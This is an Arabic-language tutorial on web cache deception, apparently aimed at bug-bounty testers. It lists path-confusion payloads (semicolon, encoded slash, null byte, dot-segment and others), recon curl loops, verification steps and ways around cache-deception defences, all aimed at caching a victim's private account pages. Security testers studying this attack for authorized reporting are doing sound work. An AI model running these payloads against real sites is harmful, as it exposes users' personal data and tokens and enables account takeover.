# 🎭 خداع الكاش (Web Cache Deception) — الدليل الكامل

خداع الكاش عكس تسميم الكاش تمامًا: هنا أنت **لا تحقن محتوى للآخرين**، بل **تخدع الكاش ليخزّن محتوى الضحية الخاص تحت رابط عام**، ثم تسحبه أنت. لو نجحت، تحصل على بيانات حساب الضحية (PII، Tokens، CSRF، أحيانًا Account Takeover) دون أن تلمس حسابك.

---

## 🔍 مرحلة الـ Recon: ماذا تبحث عنه قبل الاختبار

الثغرة تحتاج **شرطين معًا**، وبدونهما لا توجد ثغرة:

1. **الكاش يخزّن الاستجابات بناءً على الامتداد/المسار** (مثلًا كل ما ينتهي بـ `.css`، `.js`، `.jpg` يُخزَّن تلقائيًا).
2. **الـ Origin لديه Path Confusion** — أي أنه **يتجاهل** الامتداد ويعيد المحتوى الخاص الحساس (صفحة حسابك) رغم وجود `.css` في المسار.

هدفك في الـ Recon: إثبات أن هذين الشرطين موجودان **قبل** أن تبدأ الاستغلال.

### 1. اكتشف قواعد التخزين في الكاش (Cache Rules)

افحص كيف يتعامل الكاش مع الامتدادات الثابتة. اختبر كل امتداد على مسار عام وثابت:

```bash
# اختبر كل امتداد محتمل
for ext in css js jpg png gif ico svg woff woff2 ttf webp avif map json txt xml; do
  echo "=== .$ext ==="
  curl -s -I "https://target.com/assets/logo.$ext?cb=RANDOM" | grep -iE "x-cache|cf-cache|cache-control|age|via"
done
```

**ابحث عن:** أي امتداد يعيد `X-Cache: HIT` أو `Age > 0` أو `Cache-Control: public, max-age=...` — هذا هو الامتداد الذي "يثق" به الكاش.

**أنواع قواعد الكاش الشائعة:**
- **Extension-based:** كل ما ينتهي بـ `.css`/`.js`/`.jpg` يُخزَّن.
- **Path-based:** `/static/*`، `/assets/*`، `/public/*` تُخزَّن.
- **Vary-based:** بعض الكاشات تفحص `Vary: Cookie` — إذا كان موجودًا، الثغرة غالبًا غير موجودة (الاستجابة تختلف لكل مستخدم).
- **Default:** بعض الكاشات (Cloudflare الافتراضي) تخزّن فقط امتدادات معروفة.

### 2. اختبر الـ Path Confusion في الـ Origin

الآن اختبر: هل الـ Origin **يتجاهل** الامتداد ويعيد المحتوى الخاص؟ هذه هي التقنيات الكلاسيكية (من بحث Omer Gil الأصلي وتوسعاته):

**أ. الامتداد المباشر (الأكثر شيوعًا):**
```http
GET /account/settings/test.css HTTP/1.1
Host: target.com
Cookie: session=VICTIM_COOKIE
```

**ب. استخدام `;` كفاصل (Delimiter Discrepancy):**
```http
GET /account/settings;test.css HTTP/1.1
```

**ج. Encoding للـ `/`:**
```http
GET /account/settings%2Ftest.css HTTP/1.1
```

**د. Dot-segment + `;`:**
```http
GET /account/settings/..;/test.css HTTP/1.1
GET /account/settings/..%2Ftest.css HTTP/1.1
```

**هـ. Null Byte:**
```http
GET /account/settings%00test.css HTTP/1.1
```

**و. Fragment/Query في المسار:**
```http
GET /account/settings/test.css%23 HTTP/1.1
GET /account/settings/test.css? HTTP/1.1
```

**ز. Backslash:**
```http
GET /account/settings\test.css HTTP/1.1
```

**ح. امتداد مخفي في بداية المسار:**
```http
GET /account/settings/.css HTTP/1.1
GET /account/settings;/.css HTTP/1.1
```

**الهدف:** أن يعيد السيرفر **محتوى `/account/settings`** (بياناتك الحساسة) رغم أن الـ URL ينتهي بـ `.css`.

### 3. تحقق من حساسية المحتوى

افتح الاستجابة وابحث عن:
- البريد الإلكتروني، اسم المستخدم، الرقم
- الـ CSRF Token
- API Keys / Session Tokens
- بيانات الدفع / العناوين
- أي شيء لا يجب أن يُشارَك

لو المحتوى عام لا يوجد ما تسرقه، ابحث عن Endpoint آخر.

---

## ✅ التأكيد: كيف تثبت أن الثغرة حقيقية

كما في التسميم، **الانعكاس وحده لا يكفي**. يجب أن تثبت أن الكاش **خزّن** محتواك الخاص و**قدّمه لعميل آخر بدون مصادقة**.

### الخطوات القاطعة

**الخطوة 1 — سجّل دخولك واطلب الرابط المشوّه.**

```http
GET /account/settings/test.css HTTP/1.1
Host: target.com
Cookie: session=YOUR_ACTUAL_COOKIE
```

- تحقق أن الـ Body يحتوي على بياناتك الخاصة (بريدك، CSRF Token...).
- تحقق من ترويسات الكاش: `Cache-Control: public`، `X-Cache: HIT`، أو `Age > 0`.

**الخطوة 2 — اطلب نفس الرابط بدون Cookies (من متصفح مختلف / Private Mode / IP مختلف).**

```bash
curl -s "https://target.com/account/settings/test.css" -i
```

- إذا أعاد **نفس بياناتك الخاصة** → **تم التأكيد.**
- إذا أعاد صفحة تسجيل الدخول أو 404 → الكاش لم يخزّن، أو الـ Origin لم يعيد المحتوى الخاص.

**الخطوة 3 — (أقوى دليل) تحقق من `Age` بعد فترة.**

اطلب الرابط مرة أخرى بعد 5–10 ثوانٍ. إذا زاد `Age`، فأنت تقرأ من الكاش وليس من الـ Origin.

### False Positives شائعة يجب تجنبها

| السبب | لماذا ليس ثغرة |
|---|---|
| `Cache-Control: private` أو `no-store` | الكاش لا يخزّن أصلًا |
| `Vary: Cookie` في الاستجابة | كل مستخدم له نسخة، لا تسريب |
| الاستجابة 404 أو Redirect لتسجيل الدخول | لا يوجد Path Confusion |
| البيانات المعادة عامة (اسم المنتج، إلخ) | لا يوجد ضرر |
| الاستجابة تُخدم لك أنت فقط بنفس الجلسة | تحتاج جلسة منفصلة لإثبات التأثير |
| الكاش لكل مستخدم (Per-user cache) | الاستغلال لا يعمل ضد الضحية |

**قاعدة ذهبية:** لا تُبلغ عن الثغرة حتى تُثبت أنك، **بدون مصادقة**، حصلت على بيانات **مستخدم آخر** (أو بياناتك أنت من جلسة منفصلة).

---

## 🧪 الـ Payloads وتقنيات الاستغلال

### 1. الامتدادات المستهدفة (حسب قواعد الكاش)

اختبر كل امتداد محتمل — بعض الكاشات تخزّن `.css` فقط، وأخرى `.js`، وأخرى `.jpg`:

```
.css .js .jpg .jpeg .png .gif .ico .svg .svgz
.woff .woff2 .ttf .eot .otf
.webp .avif .bmp .tif .tiff
.map .json .txt .xml .pdf .csv
.mp4 .mp3 .webm .ogg
```

**نصيحة:** ابدأ بالامتدادات التي رأيتها في الـ Recon تعيد `X-Cache: HIT` على المسارات العامة.

### 2. تقنيات Path Confusion (Delimiter Discrepancy)

الكاش والـ Origin مختلفان في تفسير الفواصل. استغل الفرق:

| التقنية | الـ Payload | لماذا تعمل |
|---|---|---|
| Extension append | `/account/settings/test.css` | الكاش يرى `.css`، الـ Origin يتجاهلها |
| Semicolon | `/account/settings;test.css` | `;` فاصل مسار في بعض السيرفرات |
| Encoded slash | `/account/settings%2Ftest.css` | الكاش يفك الترميز متأخرًا |
| Dot-segment | `/account/settings/..;/test.css` | تجاوز normalization |
| Null byte | `/account/settings%00test.css` | قطع السلسلة عند الـ Origin |
| Fragment | `/account/settings/test.css%23` | `#` لا يصل للسيرفر لكنه يكفي الكاش |
| Trailing `?` | `/account/settings/test.css?` | بعض الكاشات تتجاهل الـ Query |
| Backslash | `/account/settings\test.css` | Windows/بعض السيرفرات تعامله كـ `/` |
| Hidden extension | `/account/settings/.css` | الكاش يرى امتدادًا، الـ Origin لا |
| Double extension | `/account/settings.css/test` | بعض القواعد تعتمد على أول امتداد |

### 3. الـ URLs النهائية للاستغلال

```bash
# 1) المسار الحساس + امتداد
https://target.com/account/settings/test.css

# 2) مع Semicolon
https://target.com/account/settings;test.css

# 3) Encoded slash
https://target.com/account/settings%2Ftest.css

# 4) Dot-segment bypass
https://target.com/account/settings/..;/test.css

# 5) Null byte
https://target.com/account/settings%00test.css
```

### 4. استغلال عبر الـ APIs (كثيرًا ما يُغفل)

إذا كان الـ API يعيد JSON حساسًا ويقبل امتدادات:

```http
GET /api/v1/user/profile.css HTTP/1.1
Host: target.com
Authorization: Bearer VICTIM_TOKEN
```

**ملاحظة:** هذا يعمل فقط إذا كان الكاش يخزّن `text/css` أو يتجاهل `Content-Type`.

### 5. استغلال عبر Query Parameter

بعض الكاشات تخزّن `*.css?param=value`. جرّب:

```http
GET /account/settings?x=test.css HTTP/1.1
GET /account/settings.css?session=1 HTTP/1.1
```

### 6. تجاوز "Cache Deception Armor"

بعض الـ WAFs تضيف `Cache-Control: private` أو تتحقق من `Content-Type`. جرّب:

- **تغيير Content-Type المتوقع:** استخدم امتدادًا يطابق `Content-Type` المعاد (مثلًا إذا أعاد JSON، جرّب `.json` بدل `.css`).
- **تغيير الـ Accept header:** `Accept: text/css` قد يجعل الـ Origin يعيد استجابة مخزنة.
- **تغيير الـ User-Agent:** بعض الكاشات تخزّن فقط لـ Browsers.

---

## 📋 جدول مرجعي سريع

| المتجه | مثال | الغرض |
|---|---|---|
| Extension append | `/account/settings/test.css` | الكلاسيكي |
| Semicolon | `/account/settings;test.css` | تجاوز فاصل |
| Encoded slash | `/account/settings%2Ftest.css` | Path normalization |
| Dot-segment | `/account/settings/..;/test.css` | تجاوز المسار |
| Null byte | `/account/settings%00test.css` | قطع السلسلة |
| Trailing `?` | `/account/settings/test.css?` | تجاهل Query |
| Backslash | `/account/settings\test.css` | Windows-style |
| Hidden extension | `/account/settings/.css` | كاش يرى، Origin لا |
| API extension | `/api/v1/user/profile.json` | تسريب JSON |

---

## 🧠 النموذج الذهني النهائي (والفرق عن التسميم)

| | **Cache Poisoning** | **Cache Deception** |
|---|---|---|
| من يستفيد | المهاجم يزرع محتوى للضحايا | المهاجم **يسرق** محتوى الضحية |
| من يرسل الطلب الخبيث | المهاجم | **الضحية** (تفتح رابطًا) |
| من يسحب البيانات | — | المهاجم (بدون مصادقة) |
| الشرط الأساسي | Unkeyed Input ينعكس | Path Confusion + Cache Rule |
| التأثير | XSS/Redirect لجميع المستخدمين | تسريب PII / Tokens / Account Takeover |

### خطواتك العملية عند كل هدف

1. **هل يوجد كاش؟** → افحص `X-Cache`، `Age`، `CF-Cache-Status`، `Cache-Control`.
2. **ما هي قواعد التخزين؟** → اختبر امتدادات على مسارات عامة، ابحث عن HIT.
3. **هل يوجد Path Confusion؟** → جرّب `;`، `%2F`، `%00`، `..;` على Endpoint حساس.
4. **هل المحتوى حساس؟** → افحص الـ Body: بريد، CSRF، Tokens، PII.
5. **هل خُزِّن؟** → `Age > 0` أو `X-Cache: HIT` في طلب ثانٍ.
6. **هل يُقدَّم لعميل غير مصادق؟** → اطلب بدون Cookies من متصفح/IP آخر.
7. **هل البيانات تخص مستخدمًا آخر؟** → إن نعم، **لديك تقرير قوي**. إن لا، أعد الاختبار بجلسة ضحية حقيقية أو Endpoint آخر.

إذا أثبتت الخطوات 5 و6 و7، فالثغرة صالحة وقابلة للإبلاغ. تذكّر: **القيمة الحقيقية هي إثبات سرقة بيانات لمستخدم آخر بدون مصادقة — هذا ما يميز التقرير المقبول عن المرفوض.**